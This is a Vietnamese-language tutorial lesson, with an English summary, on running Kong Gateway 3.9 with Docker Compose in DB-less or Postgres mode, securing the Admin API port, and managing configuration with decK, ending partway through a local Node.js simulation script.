  <div class="kv"><span class="k">kong migrations bootstrap</span><span class="v">One-shot command that creates Kong&#39;s schema tables inside PostgreSQL before Kong can boot in Postgres mode.</span></div>
  <div class="kv"><span class="k">Kong Manager</span><span class="v">Official web UI on port <code>8002</code> that talks to the Admin API for visually inspecting (or editing in DB mode) Kong entities.</span></div>
  <div class="kv"><span class="k">decK</span><span class="v">Kong&#39;s declarative CLI tool providing <code>validate</code>, <code>dump</code>, <code>diff</code> and <code>sync</code> to keep live Kong state aligned with Git.</span></div>
  <div class="kv"><span class="k">Configuration drift</span><span class="v">Silent mismatch between what is committed in Git and what is actually running in production, usually caused by untracked manual edits.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li><strong>One Kong container exposes two distinct planes:</strong> public Proxy on <code>8000</code>/<code>8443</code> for API traffic, private Admin API on <code>8001</code>/<code>8444</code> for control, plus Kong Manager UI on <code>8002</code>.</li>
  <li><strong>Use <code>kong:3.9</code> OSS in DB-less mode as your default:</strong> it starts fast with one container, uses minimal RAM, keeps configuration in Git (<code>_format_version: "3.0"</code>), and rejects broken reloads atomically without breaking live routes.</li>
  <li><strong>Switch to Postgres mode only when you need it:</strong> live per-entity Admin API CRUD, interactive Kong Manager edits, or DB-backed plugins like <code>rate-limiting</code> with <code>policy: cluster</code> — and always run <code>kong migrations bootstrap</code> after Postgres passes its healthcheck.</li>
  <li><strong>Never expose Admin API port <code>8001</code> to the Internet:</strong> open-source <code>kong:3.9</code> has no built-in Admin RBAC; set <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> inside Docker while strictly mapping <code>127.0.0.1:8001:8001</code> on the host.</li>
  <li><strong>Avoid <code>localhost</code> traps inside Docker:</strong> point Kong Services to Compose service names or <code>host.docker.internal</code>, never <code>localhost</code>.</li>
  <li><strong>Adopt <code>decK</code> (<code>validate → diff → sync</code>)</strong> to detect manual ClickOps drift early and keep every routing change reviewable in Git.</li>
</ul>

<a class="link-card" href="https://developer.konghq.com/gateway/" target="_blank" rel="noopener">
  <span class="lc-ico">🦍</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — Official Documentation</span><span class="lc-sub">Overview of Kong ports, configuration parameters (KONG_*), and deployment modes (note: docs track up to 3.17; verify OSS features for kong:3.9).</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — DB-less &amp; Declarative Configuration</span><span class="lc-sub">How KONG_DATABASE=off, _format_version: "3.0" YAML, and atomic POST /config reloads work under the hood.</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/deck/" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">decK — Declarative Configuration CLI for Kong</span><span class="lc-sub">Official reference for deck file validate, deck gateway dump, diff and sync workflows in GitOps pipelines.</span></span>
</a>
<a class="link-card" href="https://api-security.owasp.org/editions/2023/en/0x11-t10" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (2023)</span><span class="lc-sub">Why Security Misconfiguration (exposed admin interfaces) and SSRF rank among the highest-impact API vulnerabilities.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — More details about the October 4 outage (2021)</span><span class="lc-sub">Official postmortem showing how one unchecked network-layer configuration change can propagate globally.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bài 0.2 · Chạy Kong cục bộ bằng Docker Compose</span>
<h2>Một tệp Docker Compose là đủ dựng Kong Gateway thật trên máy — miễn bạn chọn đúng chế độ và khoá cửa phòng điều khiển</h2>
<p class="lead">Bạn đã nắm rõ API Gateway là gì và vị trí của nó bên cạnh Nginx, load balancer và service mesh. Sang bài này, ta bắt tay dựng môi trường <strong>Kong Gateway</strong> chạy thật trên máy cá nhân bằng Docker Compose: biết khi nào chọn chế độ <strong>DB-less</strong> (không cơ sở dữ liệu) hay <strong>Postgres</strong>, hiểu bốn cổng mặc định (Proxy, Admin API, Kong Manager), nhìn tận mắt chuyện gì xảy ra khi lỡ mở hớ hênh cổng <code>8001</code> ra mạng ngoài, và nắm vai trò của công cụ <strong>decK</strong> trong việc đưa cấu hình cổng vào Git. Song song với cấu hình Docker Compose sẵn chạy, bạn sẽ chạy hai mô phỏng Node.js thật trên <code>127.0.0.1</code> để kiểm chứng từng cơ chế bằng mắt.</p>

<h3>Bên trong một container Kong: bốn cổng, hai mặt phẳng và lưu ý phiên bản kong:3.9</h3>
<p>Quay lại hình ảnh toà nhà văn phòng ở bài <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a>. Khi bạn bật một container Kong, bạn không chỉ mở một cửa chính cho khách — bên trong cùng một tiến trình Kong tồn tại <strong>hai mặt phẳng tách biệt hoàn toàn</strong>:</p>

<div class="kv-grid">
  <div class="kv"><span class="k">🚪 Proxy — cổng 8000 (HTTP) &amp; 8443 (HTTPS)</span><span class="v">Cửa sảnh chính đón khách (<strong>Data Plane</strong> — mặt phẳng dữ liệu). Mặc định nghe mọi địa chỉ mạng và chuyển request API của trình duyệt, app điện thoại, đối tác xuống các service phía sau (Node.js, Spring Boot).</span></div>
  <div class="kv"><span class="k">🎛️ Admin API — cổng 8001 (HTTP) &amp; 8444 (HTTPS)</span><span class="v">Phòng điều khiển có bảng công tắc phía sau quầy (<strong>Control Plane</strong> — mặt phẳng điều khiển). Là REST API để xem sức khoẻ và thay đổi route, upstream, khoá API, plugin — mặc định CHỈ nghe <code>127.0.0.1</code> để người ngoài không chạm vào được.</span></div>
  <div class="kv"><span class="k">🖥️ Kong Manager — cổng 8002</span><span class="v">Màn hình cảm ứng gắn trên tường phòng điều khiển. Giao diện web chính thức đi kèm Kong, gọi ngầm vào Admin API để bạn nhìn trực quan toàn bộ service, route và plugin trên trình duyệt.</span></div>
  <div class="kv"><span class="k">⚙️ Quy tắc biến môi trường KONG_*</span><span class="v">Mọi tham số cấu hình của Kong đều đặt được bằng biến môi trường bắt đầu bằng <code>KONG_</code> cộng tên tham số viết hoa — ví dụ <code>declarative_config</code> trở thành <code>KONG_DECLARATIVE_CONFIG</code>.</span></div>
</div>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Mặt phẳng dữ liệu (:8000 / :8443)</span><span class="lz-v">Proxy công khai — đón lưu lượng API từ client, chạy chuỗi plugin (xác thực, giới hạn lượt gọi, cache), rồi chuyển tiếp tới upstream.</span></div>
  <div class="lz-layer"><span class="lz-k">Mặt phẳng điều khiển (:8001 / :8444)</span><span class="lz-v">Admin API — cổng REST nội bộ để hỏi <code>/status</code>, xem danh sách route, nạp lại toàn tệp cấu hình (<code>POST /config</code>) hoặc thêm/sửa/xoá thực thể ở chế độ có CSDL.</span></div>
  <div class="lz-layer"><span class="lz-k">Giao diện web (:8002)</span><span class="lz-v">Kong Manager — bảng điều khiển chạy trên trình duyệt, lấy dữ liệu từ Admin API. Chỉ đọc ở bản OSS DB-less; cho bấm thêm/sửa ở chế độ Postgres.</span></div>
  <div class="lz-layer"><span class="lz-k">Kho cấu hình (RAM hoặc Postgres)</span><span class="lz-v">Hoặc là ảnh chụp nạp vào RAM từ tệp <code>kong.yml</code> (<code>KONG_DATABASE=off</code>), HOẶC là các bảng lưu bền vững trong PostgreSQL (<code>KONG_DATABASE=postgres</code>).</span></div>
</div>

<div class="callout warn"><p><strong>Lưu ý phiên bản trước khi kéo ảnh Docker:</strong> Khoá học này dùng ảnh Docker mã nguồn mở chính thức <strong><code>kong:3.9</code></strong> (trên Docker Hub <code>hub.docker.com/_/kong</code>, giấy phép Apache-2.0; Kong đã bỏ ảnh Alpine và gói CentOS từ bản 3.4 nên bạn <em>đừng</em> tìm tag <code>kong:3.9-alpine</code>). Trang tài liệu <code>developer.konghq.com</code> hiện viết cho Kong Gateway bản có giấy phép mới hơn (tới bản 3.17 ra ngày 21/12/2026), nên khi tra tài liệu trực tuyến bạn có thể gặp những tính năng thuộc bản trả phí — như RBAC cho Admin API, plugin <code>openid-connect</code>, <code>rate-limiting-advanced</code> hay <code>canary</code> — không có sẵn trong bản mã nguồn mở <code>kong:3.9</code>.</p></div>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/docker/learn?lessonSlug=dk-9-1-file-dau-tien">Docker 9.1 (File compose đầu tiên của bạn)</a>, <a href="/courses/docker/learn?lessonSlug=dk-9-3-thu-tu-khoi-dong">Docker 9.3 (depends_on, healthcheck, thứ tự khởi động)</a>, <a href="/courses/docker/learn?lessonSlug=dk-8-2-cong-bo-cong">Docker 8.2 (Công bố cổng và cái bẫy tường lửa)</a> và <a href="/courses/docker/learn?lessonSlug=dk-8-4-toi-may-chu">Docker 8.4 (localhost, máy chủ và mạng container)</a>: cú pháp tệp Compose, cách chờ container khoẻ mạnh và cách container gọi ra máy chủ. Bài này không giảng lại cơ bản Docker Compose — ta đi thẳng vào cách chạy Kong trong Compose, hai chế độ lưu cấu hình và cách khoá cổng an toàn.</p></div>

<h3>DB-less so với Postgres: tờ nội quy in sẵn ở quầy hay cuốn sổ cái trong tủ kho</h3>
<p>Quyết định đầu tiên khi dựng Kong là <strong>Kong sẽ lưu cấu hình của mình ở đâu</strong> (danh sách Service, Route, Upstream, Consumer, Plugin). Với môi trường học trên máy và cụm nhỏ, Kong có hai chế độ kinh điển:</p>
<ul>
  <li><strong>Chế độ DB-less (<code>KONG_DATABASE=off</code> — không cơ sở dữ liệu):</strong> Hãy liên tưởng tới <strong>tờ nội quy ép nhựa in sẵn mỗi sáng đặt ngay quầy lễ tân</strong>. Bạn khai báo toàn bộ service, route và plugin trong một tệp YAML dạng khai báo (<em>declarative config</em> — <code>kong.yml</code>, mở đầu bằng <code>_format_version: "3.0"</code>) rồi trỏ biến <code>KONG_DECLARATIVE_CONFIG</code> vào đó. Kong đọc cả tệp lên RAM. Bạn không cần bật, migrate hay sao lưu container PostgreSQL nào cả. Trong lúc chạy, Admin API ở trạng thái <strong>chỉ đọc</strong> (<code>GET /status</code>, <code>GET /services</code>, <code>GET /routes</code> chạy bình thường; còn <code>POST /routes</code> thêm lẻ bị từ chối), ngoại trừ đúng một đường dẫn đặc biệt: <code>POST /config</code> — kiểm hợp lệ rồi tráo toàn bộ cấu hình trong RAM chỉ trong một nhịp (<em>atomic reload</em> — nạp nguyên khối).</li>
  <li><strong>Chế độ Postgres (<code>KONG_DATABASE=postgres</code>):</strong> Hãy liên tưởng tới <strong>cuốn sổ cái dùng chung cất trong tủ kho phòng kế toán</strong>. Bạn chạy kèm một container PostgreSQL, chạy bước khởi tạo bảng một lần bằng lệnh <code>kong migrations bootstrap</code>, rồi mới bật Kong. Lúc này Admin API mở toàn quyền ghi lẻ (<code>POST /services</code>, <code>POST /routes</code>, <code>PATCH</code>, <code>DELETE</code>), Kong Manager cho bấm tạo/sửa trực tiếp trên web, và mọi thay đổi vẫn còn nguyên sau khi khởi động lại container Kong.</li>
</ul>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bật DB-less</span><span class="lz-t">Đọc kong.yml vào RAM</span><span class="lz-d"><code>KONG_DATABASE=off</code> lên trong vài giây chỉ với 1 container; Admin API chỉ đọc trừ <code>POST /config</code> nạp cả tệp.</span></div>
  <div class="lz-step"><span class="lz-k">Bật Postgres (1)</span><span class="lz-t">Chạy Postgres + healthcheck</span><span class="lz-d">Compose bật PostgreSQL và chờ <code>pg_isready</code> báo sẵn sàng trước khi động tới Kong.</span></div>
  <div class="lz-step"><span class="lz-k">Bật Postgres (2)</span><span class="lz-t">Chạy kong migrations bootstrap</span><span class="lz-d">Container chạy một lần để tạo bảng nội bộ của Kong (services, routes, plugins) rồi thoát với mã 0.</span></div>
  <div class="lz-step"><span class="lz-k">Bật Postgres (3)</span><span class="lz-t">Chạy Kong + CRUD trực tiếp</span><span class="lz-d">Kong nối vào Postgres; Admin API và Kong Manager thêm/sửa trực tiếp và giữ cấu hình qua mọi lần restart.</span></div>
</div>

<table>
  <thead>
    <tr><th>Tiêu chí</th><th>Chế độ DB-less (<code>KONG_DATABASE=off</code>)</th><th>Chế độ Postgres (<code>KONG_DATABASE=postgres</code>)</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Số container cần bật</strong></td><td>1 (chỉ riêng <code>kong:3.9</code>)</td><td>3 bước (<code>postgres</code> + container chạy một lần <code>kong-migrations</code> + <code>kong:3.9</code>)</td></tr>
    <tr><td><strong>Nguồn sự thật (source of truth)</strong></td><td>Tệp YAML khai báo (<code>kong.yml</code>) lưu trong Git</td><td>Các bảng trong cơ sở dữ liệu PostgreSQL</td></tr>
    <tr><td><strong>Ghi qua Admin API</strong></td><td>Chỉ đọc (<code>405</code> khi <code>POST /routes</code>); nạp nguyên tệp qua <code>POST /config</code></td><td>Đủ lệnh CRUD từng thực thể (<code>POST</code>, <code>PATCH</code>, <code>DELETE</code>)</td></tr>
    <tr><td><strong>Kong Manager (:8002)</strong></td><td>Màn hình chỉ xem (read-only)</td><td>Cho bấm tạo/sửa trực tiếp (dễ phát sinh trôi cấu hình nếu không kỷ luật)</td></tr>
    <tr><td><strong>RAM &amp; điểm dễ hỏng</strong></td><td>Nhẹ RAM; không có CSDL nào chết kéo theo lúc khởi động Kong</td><td>Tốn thêm RAM cho Postgres; lỗi migration hoặc CSDL ảnh hưởng mặt phẳng điều khiển</td></tr>
    <tr><td><strong>Giới hạn plugin cần biết</strong></td><td>Không dùng được tính năng cần CSDL như <code>rate-limiting</code> với <code>policy: cluster</code> (dùng <code>policy: local</code> hoặc <code>policy: redis</code>)</td><td>Dùng được trạng thái lưu trong CSDL như <code>policy: cluster</code> hay token OAuth2 lưu DB</td></tr>
    <tr><td><strong>Hợp nhất với</strong></td><td>Mặc định suốt khoá này, quy trình GitOps, Kubernetes, laptop và VPS RAM vừa phải</td><td>Đội cần API ghi động từng phần, Control Plane của mô hình Hybrid, hoặc plugin cần DB</td></tr>
  </tbody>
</table>

<p><strong>Tình huống "nếu… thì sao" hay làm người mới giật mình ngay ngày đầu:</strong></p>
<ol>
  <li><strong>Nếu ở chế độ DB-less, bạn nạp cấu hình mới bằng <code>POST /config</code> rồi khởi động lại container Kong thì sao?</strong> Vì DB-less chỉ giữ bản vừa nạp trong RAM, khi container bật lại nó sẽ đọc lại đúng tệp <code>kong.yml</code> đang gắn trên ổ đĩa — mọi thứ nạp bằng <code>POST /config</code> mà quên cập nhật vào <code>kong.yml</code> sẽ biến mất. Đây là chủ đích thiết kế: ép Git luôn là nguồn sự thật duy nhất.</li>
  <li><strong>Nếu ở chế độ Postgres, bạn bật thẳng Kong mà quên chạy <code>kong migrations bootstrap</code> thì sao?</strong> Kong sẽ từ chối khởi động vì chưa thấy bảng schema của mình trong Postgres. Tệ hơn, nếu container migration chạy ngay trước khi Postgres kịp sẵn sàng (thiếu <code>healthcheck</code>), bước bootstrap sẽ báo lỗi kết nối và dừng giữa chừng.</li>
</ol>

<div class="note-ct"><p><strong>Góc nhìn từ hệ thống thật — VPS 6 GB RAM của cuongthai.com:</strong> cuongthai.com chạy toàn bộ Next.js, Express, PostgreSQL và Redis bằng Docker Compose trên một <strong>VPS 6 GB RAM</strong> duy nhất — nơi bộ nhớ căng từng khiến hệ điều hành giết container vì hết RAM (<code>Exited (137)</code>). Khi gắn thêm gateway lên VPS cấu hình vừa hoặc laptop sinh viên, chạy Kong ở <strong>chế độ DB-less</strong> giúp bạn đỡ phải nuôi thêm một cụm PostgreSQL thứ hai chỉ để chứa vài chục dòng route.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — ghi <code>url: http://localhost:3001</code> trong <code>kong.yml</code> rồi thắc mắc sao Kong cứ trả <code>502 Bad Gateway</code>.</strong> Bên trong container Docker, <code>localhost</code> chính là <em>bản thân container Kong</em>, không phải máy Mac/Windows nơi ứng dụng Express hay Spring Boot của bạn đang chạy. Nếu service nằm chung tệp Docker Compose, hãy gọi bằng tên service trong Compose (ví dụ <code>http://rooms-service:3001</code>). Nếu service chạy trực tiếp trên máy thật còn Kong chạy trong Docker, hãy trỏ tới <code>http://host.docker.internal:3001</code> (và khai báo thêm <code>extra_hosts: ["host.docker.internal:host-gateway"]</code> trong Compose để Linux cũng hiểu giống macOS/Windows).</p></div>

<h3>Admin API và Kong Manager: công cụ quyền lực — và cái bẫy chết người của cổng 8001</h3>
<p>Khi mở cổng Kong trong Docker Compose, có một chi tiết mạng rất tinh tế khiến nhiều bạn mới đi làm từ máy cá nhân lên VPS dính bẫy ngay:</p>
<ul>
  <li>Bên trong container, Kong mặc định chỉ cho Admin API nghe trên <code>127.0.0.1:8001</code>. Nếu bạn giữ nguyên <code>127.0.0.1</code> trong container, cơ chế chuyển tiếp cổng của Docker từ máy thật sẽ không nối vào được!</li>
  <li>Vì vậy trong Compose ta đặt <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> <em>ở bên trong container</em>, rồi khoá chặt phía máy thật bằng <strong><code>"127.0.0.1:8001:8001"</code></strong> (và <strong><code>"127.0.0.1:8002:8002"</code></strong> cho Kong Manager). Nhờ vậy chính máy bạn vẫn gọi được <code>http://127.0.0.1:8001/status</code> và mở <code>http://localhost:8002</code> trên trình duyệt, còn mọi máy khác trong cùng mạng Wi-Fi hay ngoài Internet đều không chạm được vào cổng 8001.</li>
</ul>

<p><strong>Góc kẻ xấu — điều gì xảy ra nếu bạn quên tiền tố <code>127.0.0.1:</code> và viết <code>"8001:8001"</code> trên VPS công cộng?</strong> Nhớ lại bài <a href="/courses/docker/learn?lessonSlug=dk-8-2-cong-bo-cong">Docker 8.2</a>: Docker ánh xạ <code>8001:8001</code> lên <code>0.0.0.0</code> và tự ghi luật iptables vượt qua tường lửa UFW thông thường. Nguy hiểm hơn nữa, <strong>bản mã nguồn mở <code>kong:3.9</code> KHÔNG có sẵn xác thực hay phân quyền (RBAC) cho Admin API</strong> (RBAC cho Admin API thuộc bản trả phí; cách gia cố Kong OSS trên production sẽ học kỹ ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-3-bao-mat-admin">Bài 8.3</a>). Mở cổng <code>8001</code> ra Internet chẳng khác nào đặt bảng cầu dao tổng của cả toà nhà ra ngoài vỉa hè không khoá — đúng hai lỗ hổng kinh điển <em>Security Misconfiguration</em> (cấu hình sai bảo mật) và <em>SSRF</em> (Server-Side Request Forgery — ép máy chủ gọi tới địa chỉ nội bộ) trong danh sách <strong>OWASP API Security Top 10 (2023)</strong>:</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">1. Quét cổng</span><span class="lz-t">Bot thấy cổng :8001 mở</span><span class="lz-d">Tool quét tự động dò dải IP VPS, gửi <code>GET :8001/status</code> và phát hiện ngay Admin API của Kong không có lớp chắn.</span></div>
  <div class="lz-step"><span class="lz-k">2. Gỡ chốt</span><span class="lz-t">Xoá plugin xác thực</span><span class="lz-d">Chỉ một lệnh <code>DELETE</code> là tắt sạch <code>key-auth</code> hoặc <code>jwt</code>; hoặc gọi <code>GET /key-auths</code> lấy hết khoá API của khách hàng.</span></div>
  <div class="lz-step"><span class="lz-k">3. Chiếm tuyến / SSRF</span><span class="lz-t">Chèn route cửa sau</span><span class="lz-d">Kẻ xấu tạo route mới trỏ vào dịch vụ nội bộ hoặc máy chủ của chúng, biến gateway của bạn thành cầu nối đánh cắp header và dữ liệu.</span></div>
  <div class="lz-step"><span class="lz-k">4. Phòng thủ</span><span class="lz-t">Khoá loopback + DB-less</span><span class="lz-d">Luôn ánh xạ <code>127.0.0.1:8001:8001</code>, ưu tiên DB-less (chặn ghi lẻ), và trên production đặt Admin API trong mạng riêng sau VPN.</span></div>
</div>

<p>Ngay cả khi không có kẻ tấn công bên ngoài, một thay đổi cấu hình tầng điều khiển không qua kiểm soát vẫn có thể đánh sập cả hệ thống. Trong <strong>sự cố Meta ngày 04/10/2021</strong> (theo chính bài kỹ thuật công bố ngày 05/10/2021 của Meta Engineering), một lệnh cấu hình trong đợt bảo trì định kỳ đã cắt kết nối mạng xương sống trong khi công cụ kiểm tra tự động bị lỗi nên không chặn kịp, kéo theo máy chủ DNS tự rút quảng bá BGP trên toàn cầu. Ở quy mô gần gũi hơn, ngày <strong>02/07/2026</strong>, <code>cuongthai.com</code> từng chạy nhầm bản build cũ chưa gắn route <code>/api/v1/gifs</code> khiến người dùng nhận <code>404</code>, buộc đội vận hành thêm cửa kiểm tự động (<em>smoke-test</em>) kiểm tra các route cốt lõi ngay sau mỗi lần triển khai. Cả hai bài học đều chốt cùng một kỷ luật cho tầng gateway: <strong>không sửa tay bộc phát trên hệ thống đang chạy, và luôn kiểm lại route ngay sau khi nạp cấu hình.</strong></p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — coi Kong Manager (<code>:8002</code>) là công cụ deploy trên production ("ClickOps").</strong> Kong Manager rất tiện trên máy cá nhân để bạn nhìn sơ đồ nối giữa Service, Route và Plugin. Nhưng nếu các thành viên vào Kong Manager bấm sửa trực tiếp trên staging hoặc production, thay đổi đó không nằm trong Git và không ai review. Hai tuần sau chẳng ai nhớ vì sao timeout bị đổi, và lần deploy tự động kế tiếp sẽ âm thầm ghi đè mất bản sửa tay đó.</p></div>

<h3>decK: biến cấu hình Kong thành mã nguồn có thể review trong Git</h3>
<p>Nếu bấm tay trên Kong Manager gây <strong>trôi cấu hình</strong> (<em>configuration drift</em> — trạng thái chạy thật lệch với tệp cấu hình lưu trữ), còn gõ từng lệnh <code>curl -X POST :8001/routes</code> lại khó lặp lại giống hệt giữa máy dev, staging và production, vậy ở công ty người ta quản lý Kong thế nào? Câu trả lời là <strong>decK</strong> — công cụ dòng lệnh (CLI) quản lý cấu hình khai báo chính thức của Kong.</p>
<p>Hãy ví <code>decK</code> như người kỹ sư kiểm định cầm bản vẽ đã duyệt trong Git (<code>kong.yml</code>). Trước khi động một viên gạch nào, người đó soi lỗi bản vẽ trên giấy (<code>validate</code>), đi một vòng sảnh lễ tân so bản vẽ với thực tế xem khác chỗ nào (<code>diff</code>), rồi mới chỉnh đúng những chỗ lệch cho khớp tuyệt đối (<code>sync</code>):</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Sửa tệp <code>kong.yml</code> trên một nhánh Git</div><div class="lz-nsub">Khai báo đủ Services, Routes, Consumers và Plugins bằng YAML (<code>_format_version: "3.0"</code>) để mọi thay đổi đều có tên người sửa, lời nhắn commit và lịch sử đối chiếu.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle"><code>deck file validate kong.yml</code></div><div class="lz-nsub">Kiểm lỗi cú pháp và lược đồ ngay trên máy (offline) trong tích tắc — bắt sạch lỗi thiếu trường hay sai đường dẫn trước khi chạm tới gateway thật.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle"><code>deck gateway diff kong.yml --kong-addr http://127.0.0.1:8001</code></div><div class="lz-nsub">Chạy nháp so với Admin API đang chạy: in rõ từng dòng sẽ thêm (<code>creating</code>), sửa (<code>updating</code>) hay xoá (<code>deleting</code>) — lột trần ngay mọi chỉnh sửa bấm tay bị lệch.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle"><code>deck gateway sync kong.yml --kong-addr http://127.0.0.1:8001</code></div><div class="lz-nsub">Đẩy trạng thái chuẩn lên Kong cho khớp 100% với tệp YAML (rất mạnh ở chế độ Postgres và dùng gọn trong CI/CD). Khi mới tiếp quản một cụm Kong Postgres cũ chưa có file, dùng <code>deck gateway dump</code> để xuất ra YAML trước.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Smoke-test sau khi đồng bộ</div><div class="lz-nsub">Gọi thử các tuyến chính qua cổng Proxy <code>8000</code> để chắc chắn trả đúng mã trạng thái mong đợi (<code>200</code>/<code>401</code>, không dính <code>404</code> hay <code>502</code> bất ngờ).</div></div></div>
</div>

<p>Bài này dừng ở mức giúp bạn hiểu rõ vai trò và bốn lệnh cốt lõi của <code>decK</code>; cách tách nhiều tệp cấu hình cho đội đông người, gắn vào GitHub Actions và quy trình GitOps trọn vẹn sẽ được học sâu ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-3-khai-bao">Bài 1.3 (Cấu hình khai báo và GitOps cho gateway)</a>.</p>

<h3>Chạy thử từng bước: mô phỏng thật bằng Node.js — và bộ tệp Docker Compose Kong 3.9 chạy trên máy bạn</h3>
<p>Ta tách bạch hai lớp rất rõ ràng: lớp thứ nhất là <strong>hai chương trình Node.js 22+ chạy thật trên máy soạn (macOS arm64, Node v22.23.3)</strong> kèm output kiểm chứng từng dòng; lớp thứ hai là <strong>bộ tệp Docker Compose và <code>kong.yml</code> cho Kong OSS <code>kong:3.9</code></strong> để bạn tự chạy bằng Docker trên máy mình (đoạn Docker/Kong chưa chạy trên máy soạn vì máy soạn không cài Docker hay Kong, nên không kèm khối output giả).</p>

<p><strong>Demo 1 — Kiểm chứng tận mắt khác biệt Admin API giữa DB-less và Postgres trên <code>127.0.0.1</code>:</strong> Lưu tệp <code>chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</code> rồi chạy bằng Node 22+. Phần A cho thấy chế độ DB-less chặn ghi lẻ <code>POST /routes</code> bằng mã <code>405</code>, cho nạp nguyên khối qua <code>POST /config</code>, và khi nạp tệp hỏng sẽ từ chối <code>400</code> nhưng vẫn giữ nguyên route đang sống. Phần B cho thấy chế độ Postgres nhận ghi lẻ <code>POST /services</code> + <code>POST /routes</code> và giữ nguyên route sau khi tắt bật lại tiến trình gateway:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</span>
<span class="tok-comment">// Chạy với Node 22+: node chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</span>
import http from 'node:http';

const PORT_ROOMS = 21435;
const PORT_BOOKINGS = 21436;
const PORT_DBLESS_PROXY = 21437;
const PORT_DBLESS_ADMIN = 21438;
const PORT_DB_PROXY = 21439;
const PORT_DB_ADMIN = 21440;

const readJsonBody = (req) =&gt;
  new Promise((resolve, reject) =&gt; {
    const chunks = [];
    req.on('data', (chunk) =&gt; chunks.push(chunk));
    req.on('end', () =&gt; {
      try {
        const raw = Buffer.concat(chunks).toString('utf8');
        resolve(raw ? JSON.parse(raw) : {});
      } catch (err) {
        reject(err);
      }
    });
    req.on('error', reject);
  });

const listen = (server, port) =&gt;
  new Promise((resolve, reject) =&gt; {
    server.once('error', reject);
    server.listen(port, '127.0.0.1', () =&gt; resolve());
  });

const close = (server) =&gt;
  new Promise((resolve) =&gt; server.close(() =&gt; resolve()));

<span class="tok-comment">// Service phía sau 1: Phòng lab của LabFlow (Node.js)</span>
const roomsService = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(
    JSON.stringify({
      service: 'rooms-service',
      path: req.url,
      rooms: ['Lab-A101', 'Lab-B204'],
    }),
  );
});

<span class="tok-comment">// Service phía sau 2: Đặt lịch của LabFlow (giả lập Spring Boot)</span>
const bookingsService = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(
    JSON.stringify({
      service: 'bookings-service',
      path: req.url,
      bookingsToday: 3,
    }),
  );
});

<span class="tok-comment">// Hàm dựng cặp gateway mini (cổng Proxy + cổng Admin API)</span>
function createMiniKong({ mode, store }) {
  const proxyServer = http.createServer(async (req, res) =&gt; {
    const urlPath = req.url ?? '/';
    const route = store.routes.find((r) =&gt; urlPath.startsWith(r.pathPrefix));
    if (!route) {
      res.writeHead(404, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: 'no Route matched with those values' }));
      return;
    }
    const svc = store.services.find((s) =&gt; s.name === route.service);
    if (!svc) {
      res.writeHead(502, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: 'upstream service missing' }));
      return;
    }
    const forwardPath = route.stripPath
      ? urlPath.slice(route.pathPrefix.length) || '/'
      : urlPath;
    const upstream = await fetch(&#96;&#36;{svc.url}&#36;{forwardPath}&#96;);
    const body = await upstream.text();
    res.writeHead(upstream.status, {
      'Content-Type': 'application/json',
      'X-Kong-Mode': mode,
      'X-Matched-Route': route.name,
    });
    res.end(body);
  });

  const adminServer = http.createServer(async (req, res) =&gt; {
    const method = req.method ?? 'GET';
    const urlPath = req.url ?? '/';

    if (method === 'GET' &amp;&amp; urlPath === '/status') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(
        JSON.stringify({
          mode,
          database: mode === 'db-less' ? 'off' : 'postgres-sim',
          services: store.services.length,
          routes: store.routes.length,
        }),
      );
      return;
    }

    if (method === 'GET' &amp;&amp; urlPath === '/routes') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ data: store.routes }));
      return;
    }

    <span class="tok-comment">// Chế độ DB-less: POST /config kiểm hợp lệ rồi thay nguyên bản cấu hình trong RAM</span>
    if (method === 'POST' &amp;&amp; urlPath === '/config') {
      if (mode !== 'db-less') {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ message: '/config is only for DB-less mode' }));
        return;
      }
      const next = await readJsonBody(req);
      const serviceNames = new Set((next.services ?? []).map((s) =&gt; s.name));
      const invalidRoute = (next.routes ?? []).find(
